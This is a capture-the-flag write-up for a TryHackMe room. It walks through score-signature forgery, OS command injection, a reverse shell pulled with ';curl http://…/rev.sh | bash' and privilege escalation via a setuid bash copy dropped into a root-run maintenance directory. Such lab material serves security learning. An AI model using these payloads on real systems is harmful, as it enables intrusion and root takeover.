# TryHackMe – SQ1: The Unwinnable Game Writeup

| | |
|---|---|
| **Room** | [https://tryhackme.com/room/sq1-the-unwinnable-game-se4d](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d) |
| **Difficulty** | Easy |
| **Category** | Web and Linux |

> **Disclaimer:** This is my first writeup, so if I'm doing something wrong or bad, please let me know!
> I got help from AI only for the GFM syntax because it's my first writeup. I want to be transparent about AI usage.
> Flags and passwords are redacted (if I don't forget). Try the room yourself first.

---

## Table of Contents
1. [Overview](#overview)
2. [Reconnaissance](#reconnaissance)
3. [Enumeration](#enumeration)
4. [Initial Access](#initial-access)
5. [Privilege Escalation](#privilege-escalation)

---

## Overview
The room features a seemingly unwinnable browser game with an insecure score validation mechanism. By abusing the application's trust in client-side data, we gain access to a restricted area where an OS command injection vulnerability leads to remote code execution (RCE).

From there, we'll enumerate the Linux machine, pivot to another local user through insecure credential management and use a directory that executes commands at elevated privilege.

---

## Reconnaissance
I started with an nmap scan to see which ports were open:

```bash
sudo nmap -sV -sC -T4 -p- 10.112.151.198

```

**Results:**

<img width="763" height="254" alt="image" src="https://github.com/user-attachments/assets/1ec269d5-2d9c-4d30-b218-5bab93aab66d" />


The port 22 and 31337 are open. We can see a webapp being hosted on 31337

---

## Enumeration
When we go to the website we see a whack a mole type of game

<img width="832" height="709" alt="image" src="https://github.com/user-attachments/assets/b7d49be8-d4d5-4e44-a2f6-d49935305a4d" />

We can start by trying to find hidden directories but the room description says we will not be needing any wordlists so I don't have high hopes on this.
```bash
gobuster dir -u http://10.112.151.198:31337 -w /usr/share/wordlists/dirb/common.txt -x php,html,zip,txt
```
<img width="515" height="310" alt="image" src="https://github.com/user-attachments/assets/52d644cc-1a97-4606-8672-799d4916915f" />

and as expected we find nothing except /vault which redirects back to the root of the website. I'm guessing we're gonna need some type of token to enter there
and I'm also guessing we're gonna have to win that game to get that token.
  We can try inspecting the requests in Burp.
  <img width="1534" height="408" alt="image" src="https://github.com/user-attachments/assets/8d0aa929-81db-4bdb-8a07-e284b5bb3389" />

I wonder what happens if I change the score from 4 to 10 and send it as is.

<img width="321" height="190" alt="image" src="https://github.com/user-attachments/assets/75222657-7a11-43db-95cd-2b951604eaea" />

And the signature check fails. But we can see in Burp that for the same score we always send the same signature so it means that the key or whatever doesn't rotate or change.
Our next step should be finding the key that signs the scores. We can look at the javascript source code for some clues.

<img width="784" height="861" alt="image" src="https://github.com/user-attachments/assets/2e4161b7-7ea4-4a34-b314-792d60c323cb" />

and voila! We now know the secret key and the algorithm used to signing it. 

We can either use the source code and modify it to print whatever hash we want (But I'm bad at JS so we pass that) write a small python script
or use online tools to generate our signature. Because I'm also not too familiar with python libraries for hashing and encryption and stuff I decided to go with online tools

https://www.devglan.com/online-tools/hmac-sha256-online

<img width="813" height="849" alt="image" src="https://github.com/user-attachments/assets/a203707b-7e6a-4f1a-b8d4-abbc2fd40c70" />

We can see it generated the same signature that we inspected on Burp! Now let's try the score 10 because yeti loves round numbers and 10 seems like a round number.

<img width="1535" height="412" alt="image" src="https://github.com/user-attachments/assets/81c2d74d-5a86-4866-bfb9-a2842f7c47ff" />

Okay maybe 10 is not that round of a number... Let's try 100

<img width="1539" height="408" alt="image" src="https://github.com/user-attachments/assets/197e2495-b163-4448-90c3-30d01b71138d" />

aand it works. Because I'm using burp with foxy proxy I can't do "Open response in browser" so I'll just intercept the next post score request and change the score with 100 and the signature needed.

<img width="741" height="437" alt="image" src="https://github.com/user-attachments/assets/af3d535b-b5bb-4152-96f5-b90fa7cf9113" />

aaand we're in the vault with our needed jwt token and also there is a flag welcoming us.



## Initial Access

In the vault there is some type of "file recovery tool" thingy. My first instinct was trying path traversal and getting some type of ssh keys but it failed.

<img width="587" height="235" alt="image" src="https://github.com/user-attachments/assets/eb6700d6-f5fa-4fc2-9d7f-a02ec2e50b9f" />

I tried with many different combination of paths and "../"s and none worked.
Then I tried putting semicolon and typing some command and this happened:

<img width="607" height="239" alt="image" src="https://github.com/user-attachments/assets/35803524-dca4-4bfb-9da0-300e86d81b7c" />

Now we know we have remote code execution on the machine.
We can try pasting our reverse shell command after semicolon but after doing many ctfs it feels unreliable.
I'll be hosting the payload myself and curl it onto the target instead.

<img width="1735" height="126" alt="image" src="https://github.com/user-attachments/assets/77d7f0ed-b368-4cb3-b9f6-05e5716a2626" />

I'm typing ";curl http://192.168.154.14/rev.sh | bash" into the field so it pulls the file from me and pipes it into the bash.
If this doesn't work I'll try saving the file to the target and executing it next.

<img width="1920" height="251" alt="image" src="https://github.com/user-attachments/assets/163d301c-a08b-475b-bc80-27bb40c86391" />

it works thankfully. Now we have our shell and we can find our next flag easily:

<img width="469" height="445" alt="image" src="https://github.com/user-attachments/assets/573f776b-fa5b-4eea-a71d-3eb8fead5299" />



## Privilege Escalation
After trying 
```bash
getcap -r / 2>/dev/null
```
and

```bash
find / -perm -4000 -type f 2>/dev/null
```
and not finding anything interesting I check the kernel version out of curiousity

<img width="900" height="67" alt="image" src="https://github.com/user-attachments/assets/b0888143-bc01-4970-a808-ab51e65e67d2" />

it's a shame that they're making brand new machines and still using old and vulnerable kernel versions. 
We could use CVE-2026-31431 (the copyfail) and get root in 30 seconds which I've tried and confirmed it works
But we're better than that so we'll ignore it.

After checking crontab and not finding anything and a bit more enumeration (basically just going into random directories and looking around)
we find another flag in opt, basically telling us "you're looking at the right place"

<img width="581" height="281" alt="image" src="https://github.com/user-attachments/assets/9b357ab3-b8fc-422f-8797-33fa99c23de6" />

If we had execution permissions on the root owned thingy we could look for some path or library hijacking shenanigans but we'll pass it for now. 
We can check the recover.sh and see it's probably what was behind the /vault's backend

<img width="628" height="475" alt="image" src="https://github.com/user-attachments/assets/3b80800b-d866-4a68-9870-6d6ab8583c65" />

Nothing interesting here. We can also take a look at keygen.py:

<img width="673" height="488" alt="image" src="https://github.com/user-attachments/assets/c99f0a7e-7118-458b-aa43-7687ed73e24a" />

That's interesting. It says it "regenerates" the user "operator"'s password. We know that user exists because he had a folder in /home directory.
Let's try running it.

<img width="482" height="71" alt="image" src="https://github.com/user-attachments/assets/ebf67477-47dc-4e78-8cc3-c05879a3be0e" />


Okay we got "something" that's supposed to be operator's password. Let's try switching users

<img width="496" height="122" alt="image" src="https://github.com/user-attachments/assets/8159a2b8-ce34-4738-9525-fb46b0f9042c" />

and it works! Now we can snoop around operator's home directory.

<img width="615" height="210" alt="image" src="https://github.com/user-attachments/assets/4c3195bc-cdd3-421b-881d-726ec24ca1e1" />

There is a README file besides the flag. let's take a look at it.

<img width="562" height="184" alt="image" src="https://github.com/user-attachments/assets/d7785d99-c544-4fdb-9c63-7607cce2fe5f" />

Hmm, very interesting. It basically says "You're not allowed to have sudo, instead drop it in the maintenance whatever you want to execute as sudo"
Let's try it then.

<img width="486" height="50" alt="image" src="https://github.com/user-attachments/assets/9ca2ff72-37d5-4af9-befc-9c2c7ffbb115" />

```bash
#!/bin/bash
cp /usr/bin/bash /tmp/bash2
chmod +s /tmp/bash2
```
and the moment we added it it spawned in /tmp

<img width="386" height="83" alt="image" src="https://github.com/user-attachments/assets/40fd7746-7259-48e7-bebf-8d0ee7e33a3c" />

Now let's try running it:

<img width="435" height="82" alt="image" src="https://github.com/user-attachments/assets/abe42fae-9493-446d-88cb-f04d4de1b897" />

We need the -p flag to keep its effective UID on execution.


## References 
- [Devglan]([https://gtfobins.github.io/](https://www.devglan.com/online-tools/hmac-sha256-online))
